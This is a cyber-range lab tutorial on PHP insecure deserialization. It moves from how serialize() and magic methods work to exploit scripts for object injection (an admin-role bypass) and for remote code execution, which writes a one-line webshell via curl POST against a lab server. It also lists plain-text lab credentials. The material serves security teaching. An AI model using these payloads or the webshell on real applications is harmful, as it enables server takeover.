## **INTRODUCTION**

Insecure deserialization is a vulnerability class that occurs when attacker-controlled or untrusted user input is deserialized, leading to interference with the application logic. An attacker could exploit Insecure deserialization vulnerabilities to achieve several outcomes, including remote code execution, authentication bypass, object Injection, etc.

This scenario includes the following sections:

- Understanding how serialization and deserialization work in PHP
    
- Understanding insecure deserialization vulnerabilities
    
- Detecting insecure deserialization vulnerabilities
    
- Exploiting insecure deserialization vulnerabilities
    
- Mitigating insecure deserialization vulnerabilities
    

## **UNDERSTANDING SERIALIZATION AND DESERIALIZATION IN PHP**

### How Serialization Works

Serialization is the process of converting an object into a binary or textual format that can be preserved to store the object or transmit it as part of a communication process. Serialization ensures that the object can be restored later and maintains its original structure and state.

To store an object or transmit it over a network, PHP allows for the serialization of the object using the `serialize($object)` function, which works as follows.

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/2ceabf8e_serialization.png)

### How Deserialization Works

Deserialization is the reverse of serialization. It is the process of rebuilding a data structure or object from a serialized object (series of bytes or a string) to utilize the object. PHP allows for the serialization of the object using the `unserialize($serialized_string)` function, which works as follows.

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/13ec03cd_deserialization.png)

## **UNDERSTANDING INSECURE DESERIALIZATION VULNERABILITIES IN PHP**

### How Insecure Deserialization Works

Insecure deserialization occurs when attacker-controlled or untrusted user input is deserialized, leading to tampering with application logic or compromising the web server hosting the application. Serialized strings are deserialized in PHP using the `unserialize()` function,

Below is an illustration of how insecure deserialization works.

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/60336f98_insecure_deserialization.png)

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM that can be used for receiving reverse connections.

Browser-based access is provided via the web service for GUI and SSH service for the webshell.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.50|rangeadmin|password_CR1|
|UbuntuServer|192.168.125.40|rangeadmin|password_CR1|

For VPN access steps, see the Rules section.

## **EXPLOITING INSECURE DESERIALIZATION VULNERABILITIES**

### Objective

The objective of this lab is to :

- Practically teach you how serialization and deserialization work in PHP.
    
- Practically teach you how magic functions work in PHP.
    
- Practically teach you how to identify insecure deserialization vulnerabilities.
    
- Practically teach you how to exploit insecure deserialization vulnerabilities to achieve object injection.
    
- Practically teach you how to exploit insecure deserialization vulnerabilities to achieve remote code execution.
    

## **LAB 1: PRACTICAL EXAMPLE - SERIALIZATION**

- Launch a terminal and navigate to the `cd examples` directory. Run the `serialization.php` file, which contains the following code
    

```
<?php

class Auth{
  public $username = 'daniel';
  public $role = 'guest';
}

$user = new Auth();
print_r("Welcome : ".$user->username. " your role is : ".$user->role."\n");
print_r(serialize($user));

?>
```

```
cd ~/examples
php -f serialization.php
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/42b4053a_serialization_example.png)

The PHP object has been represented as a serialized string. The serialized string can be broken down as follows:

- `O` - represents an object. Objects are represented in the format `O:length_of_class_name:"class_name":number_of_properties:{properties}`
    
- `s` - stands for string. Takes the format `s:length_of_string:"string"`e.g. `s:8:"username"` represents a string(`username`) of length `8`
    
- `d` - stands for float. Takes the format `d:float`
    
- `i` - stands for integer. Takes the format `i:integer`
    
- `b` - represents boolean. Takes the format `b:boolean`
    
- `a` - represents array. Takes the format `a:number_of_elements:{elements}`
    

Most data types are represented in the form of `data_type:data` when in serialized format.

## **LAB 2: PRACTICAL EXAMPLE - DESERIALIZATION**

- Launch a terminal and navigate to the `~/examples` directory. Run the `deserialization.php` file, which contains the following code
    

```
<?php

class Auth{}


$serialized_string='O:4:"Auth":2:{s:8:"username";s:6:"daniel";s:4:"role";s:5:"guest";}';
$unserialized=unserialize($serialized_string);
print_r($unserialized);

print_r("Welcome : ".$unserialized->username. " your role is :".$unserialized->role);

?>
```

```
cd ~/examples
php -f deserialization.php
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/ada7ffbb_deserialization_example.png)

## **PHP MAGIC METHODS**

PHP contains some magic methods that are utilized during serialization and deserialization. PHP magic methods are special methods that begin with a double underscore, e.g. `__sleep` and are automatically invoked by the PHP interpreter in response to certain actions. Magic methods allow developers to implement functionality to be triggered when specific events occur.

- `__construct()` is invoked when an object is instantiated or created.
    
- `__destruct()` is invoked when an object is destroyed
    
- `__sleep()` is invoked when an object is being serialized.
    
- `__wake()` is invoked when an object is being
    
- `__toString()` is invoked when an object is converted to a string, i.e. when it is used in a string context(e.g. when echoed)
    

Below is a code snippet of how some of the PHP magic methods can be implemented.

```
<?php
class MyClass {
    public $s = "This is a test";

    
    function __construct(){
        echo "__construct method called";
    }
    
    function __toString()
    {
        echo '__toString method called';
        return $this->s;
    }

    function __wakeup(){
        echo "__wakeup method called";
    }
    
    function __sleep(){
        echo "__sleep method called";
    }

    function __destruct(){
        echo "__destruct method called";
    }

}
?>
```

## **LAB 3: PRACTICAL EXAMPLES - MAGIC FUNCTIONS**

- To better understand how `__construct()` and `__destruct()` work, launch a terminal, and navigate to the `~/examples` directory. Run the `construct_deconstruct.php` file, which contains the following code
    

```
<?php
class MyClass {
    public $s = "This is a test";

    function __construct(){
        echo "__construct method called\n";
    }

    function __destruct(){
        echo "__destruct method called\n";
    }

}

$test=new MyClass();

?>
```

```
php -f construct_destruct.php
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/21d80173_construct_destruct.png)

- To better understand how `__toString()` works, launch a terminal and navigate to the `~/examples` directory. Run the `to_string.php` file, which contains the following code
    

```
<?php
class MyClass {
    public $s = "This is a test";
    
    function __toString()
    {
        echo "__toString method called\n";
        return $this->s;
    }


}

$test=new MyClass();
echo $test;

?>
```

```
php -f to_string.php
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/c19f8d72_to_string.png)

- To better understand how `__sleep()`and `__wakeup()` work, launch a terminal, and navigate to the `~/examples` directory. Run the `sleep_wake.php` file, which contains the following code
    

```
<?php
class MyClass {
    public $s = "This is a test\n";

    function __wakeup(){
        echo "__wakeup method called during deserialization\n";
    }
    
    function __sleep(){
        echo "__sleep method called during serialization\n";
        return array();
    }

}

$test=new MyClass();

echo  "Before serialization\n";
$serialized=serialize($test);
echo  "After serialization\n\n";


echo  "Before deserialization\n";
unserialize($serialized);
echo  "After deserialization\n";
?>
```

```
cd ~/examples
php -f sleep_wake.php
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/f6df4a38_sleep_wake.png)

## **EXPLOITING INSECURE DESERIALIZATION VULNERABILITIES**

## **LAB 4: PHP DESERIALIZATION ATTACKS - OBJECT INJECTION**

An attacker can abuse insecure deserialization vulnerabilities to conduct object injection.

- Launch a terminal and navigate to the `~/examples` directory. View the `objection_injection.php` file, which contains the following code
    

```
     1  <?php
     2  class Example2
     3  {
     4    public $userdetails; //object user details
     5    public $role;
     6    function __destruct(){
     7        if (isset($this->userdetails->isAdmin)){
     8            $this->role='Admin';
     9            // login as admin
    10        }else{
    11            $this->role='User';
    12        }
    13        echo 'Welcome here '.$this->role. "\n";
    14    }
    15  }
       
    16  if (isset($argv[1]) && !(empty($argv[1]))){
    17   $serialized_string=$argv[1];
    18  }else{
    19   die("No serialized string provided as argument");
    20  }
       
    21  echo $serialized_string."\n";
    22  unserialize(strval($serialized_string));
       
    23  ?>
```

- From the above code:
    
    - A class `Example2` is defined
        
    - The class has two entities defined, an object `$userdetails (line 4)` and a string `$role (line5)`
        
    - The class also has a destructor method that will be called as soon as there are no other references to a particular object, or in any order during the shutdown sequence `(line 6)`.
        
    - When the destructor method is called, it checks if the `$userdetails` object has a property`isAdmin`, if the property is set, the user gets authenticated with admin privileges. `(line 7)`
        
    - By default, the `$userdetails` object is not instantiated and does not contain the `isAdmin`property, therefore, the user gets authenticated as a guest.
        
    - The code also calls the `unserialize()` function on attacker-controlled input, which can lead to insecure deserialization `(line 22)`.
        

- We must inject the `$userdetails` object and set the `isAdmin`property to exploit the vulnerability. To achieve this, we need to:
    
    - Create a new file `object_exploit.php`
        
    - Create the original `Example2` class that is unserialized in the vulnerable code. This helps maintain the original structure.
        
    - Create a blank class, e.g. `Example1,` that will be instantiated into the `$userdetails` object.
        
    - Create a `__construct` method inside `Example2` that will be called automatically when the object is created.
        
    - Instantiate a new object from the `Example1` class and set it as the value for `$userdetails` .
        
    - Add a new property`isAdmin` to the new object.
        
    - Create the malicious object and serialize it into a string.
        
- Run the `object_exploit.php` file, which contains the following code
    
    ```
    <?php
    class Example1{} // Create a dummy class that will be instantiated in Example2
    
    
    class Example2{ //Original class that was in the vulnerable code
    
        public $userdetails;
        function __construct(){
            $this->userdetails=new Example1();
            $this->userdetails->isAdmin='Admin';
        }
    }
    
    $malicious_object=new Example2();
    echo serialize($malicious_object);
    ?>
    ```
    
- After running the exploit, you get the output `O:8:"Example2":1:{s:11:"userdetails";O:8:"Example1":1:{s:7:"isAdmin";s:5:"Admin";}}` . You can use this serialized string as the input to the `objection_injection.php`
    

```
php -f object_exploit.php

php -f objection_injection.php 'O:8:"Example2":1:{s:11:"userdetails";O:8:"Example1":1:{s:7:"isAdmin";s:5:"Admin";}}'
php -f objection_injection.php 'O:8:"Example2":1:{s:11:"userdetails";O:8:"Example2":1:{s:7:"isAdmin";s:5:"Admin";}}'
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/6ec92780_injected_one.png)

- In `2`, we get an error message:
    

```
 PHP Warning: Example2::__destruct(): The script tried to access a property on an incomplete object. Please ensure that the class definition "Example1" of the object you are trying to operate on was loaded before unserialize() gets called or provide an autoloader to load the class definition in /home/rangeadmin/examples/objection_injection.php on line 7
```

- This is because the class `Example1` in our exploit is undefined in the `object_injection.php` file. This error can be bypassed in two ways:
    
    - We can replace `Example1` in our malicious serialized string with `Example2` as shown in `3`. However, even though this approach works, it prints the welcome message twice, as Admin and User.
        
    - Another way to bypass the error message is by using an inbuilt or predefined PHP class as a replacement for the `Example1` class.
        
        - The `DateTime` class is a good example of an inbuilt class.
            
        - We can edit the `object_exploit.php` file to the following
            

```
<?php
class Example2{ //Original class that was in the vulnerable code

    public $userdetails;
    function __construct(){
        $this->userdetails=new DateTime(); // replaced the Example1 class with DateTime which is inbuilt
        $this->userdetails->isAdmin='Admin';
    }
}

$malicious_object=new Example2();
echo serialize($malicious_object);
?>
```

- After running the new exploit, we get authenticated as Admin
    

```
php -f object_exploit2.php

php -f objection_injection.php 'O:8:"Example2":1:{s:11:"userdetails";O:8:"DateTime":4:{s:4:"date";s:26:"2024-08-06 12:55:07.128219";s:13:"timezone_type";i:3;s:8:"timezone";s:3:"UTC";s:7:"isAdmin";s:5:"Admin";}}'
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/dfde8052_object_injected.png)

## **LAB 5: PHP DESERIALIZATION ATTACKS - REMOTE CODE EXECUTION**

We have a simple web application that logs the IP address of the last person to visit the web application. The web application also deserializes attacker-controlled input sent via a POST request.

In this lab, we will exploit the vulnerability to gain remote code execution on the web server.

- Launch Firefox and visit the URL
    

```
 http://192.168.125.40
```

- After accessing the web application, we can see our attacker IP was logged as well as the date.
    
    ![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/c9431301_rce_1.png)

- We can view the source code of the web application by visiting the URL
    

```
 http://192.168.125.40?source=
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/d87cc56f_rce_2.png)

- From the source code, we can see that:
    
    - A class `Logger` is created which has a filename variable that is set to a constant string (`/tmp/logfile`) and a content variable. When an object is instantiated, the `__construct` method is called which sets the `$content` variable to the specified content.
        
    - The `__destruct` method is also called which prints the content logged in the `$file` variable.
        
    - The web application checks if a `source` parameter has been set. If the parameter is set, it will display the source code and exit.
        
    - The web application checks if a parameter `input` has been sent via the POST method and deserializes the input.
        
    - If the `input` parameter is not set, the web application fetches the IP address of the user, generates a log message, and writes it to the defined log file (`/tmp/logfile`)
        
- After confirming the web application is vulnerable to insecure deserialization, we can exploit this vulnerability to write a webshell granting us remote code execution on the server. Using the above information, we can craft an exploit that:
    
    - Creates the Logger to maintain the original structure
        
    - Creates a class variable `$file` and makes it accept an attacker-controlled file name
        
    - Creates a class variable `$content` and makes it accept an attacker-controlled message, in our case a webshell
        
    - Creates an object and serializes it
        

- Create a `nano exploit.php` file which contains the following code
    

```
<?php
class Logger{ // Use the class in the original code
    public $file='./shell.php'; // Change the filename to a new attacker-controlled file
    public $content;

    function __construct($content){ // create a constructor to fetch the content and store it in the $content variable
        $this->content=$content;
    }
}
$content='<?php system("id");?>'; // Create the content for the webshell
$user=new Logger($content); // Create an object with the content
print_r(serialize($user)); // Serialize the malicious object into a string and print it
?>
```

- After running the `exploit.php` , we get the following serialized string, which we can now send to the web application via a POST request. `O:6:"Logger":2:{s:4:"file";s:11:"./shell.php";s:7:"content";s:21:"<?php system("id");?>";}`
    

```
cat exploit.php

php -f exploit.php
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/c685725f_rce_3.png)

```
curl -X POST -d 'input=O:6:"Logger":2:{s:4:"file";s:11:"./shell.php";s:7:"content";s:21:"<?php system("id");?>";}' http://192.168.125.40
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/03abc345_rce_4.png)

- After sending the POST request, the content is reflected in the response indicating the malicious web shell was written successfully. The webshell can now be accessed by navigating to the URL
    

```
http://192.168.125.40/shell.php
```

- We can also shorten the exploit by avoiding the use of the `__constructor` method. To make the exploit shorter, edit the `exploit.php` file and change it to the following
    

```

<?php
class Logger{ // Use the class in the original code
    public $file='./shell.php'; // Change the filename to a new attacker-controlled file
    public $content='<?=`$_GET[0]`?>'; // Shortest PHP webshell
}
 // Create the content for the webshell
$user=new Logger(); // Create an object with the content
print_r(serialize($user)); // Serialize the malicious object into a string and print it
?>
```

- Run the file like before and send the generated serialized string via a POST request to create the webshell as ``O:6:"Logger":2:{s:4:"file";s:11:"./shell.php";s:7:"content";s:15:"<?=`$_GET[0]`?>";}``
    

```
cat exploit.php

php -f exploit.php
curl -X POST -d 'input=O:6:"Logger":2:{s:4:"file";s:11:"./shell.php";s:7:"content";s:15:"<?=`$_GET[0]`?>";}' http://192.168.125.40
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/d5301bbf_rce_5.png)

- Using the new webshell, read the flag stored at `/flag.txt`
    

```
curl 'http://192.168.125.40/shell.php?0=id'
```

![](https://cdn.cyberranges.com/public/user/668bc5a51db171001b2e072c/e59f8d7a_rce_6.png)

## **MITIGATING INSECURE DESERIALIZATION VULNERABILITIES**

Insecure deserialization vulnerabilities can be mitigated by implementing the following measures:

- Ensure strict validation of user-supplied data and parameters to prevent injection attacks and unauthorized requests.
    
- Keep all libraries and dependencies up-to-date with security patches to mitigate vulnerabilities in serialization/deserialization components.
    
- Perform regular security reviews, code audits, and vulnerability assessments targeting deserialization vulnerabilities to identify and address potential issues.
    

## **CONCLUSION**

In conclusion, insecure deserialization vulnerabilities can cause adverse effects when untrusted data is improperly handled, potentially leading to serious security breaches. To mitigate these risks, it is essential to implement stringent validation and sanitization of serialized data, use secure serialization mechanisms, and adopt comprehensive security practices to protect your application from exploitation.

## **REFERENCE**

- [OWASP Top 10 - 2017](https://owasp.org/www-project-top-ten/2017/A8_2017-Insecure_Deserialization)
    
- [OWASP Top 10](https://owasp.org/www-community/vulnerabilities/Insecure_Deserialization)
    
- [PHP manual](https://www.php.net/manual/en/function.unserialize.php)
    
- [PHP Manual 8.4](https://www.php.net/manual/en/language.oop5.magic.php)
    
- [Sjoerd Langkemper](https://www.sjoerdlangkemper.nl/2021/04/04/remote-code-execution-through-unsafe-unserialize/)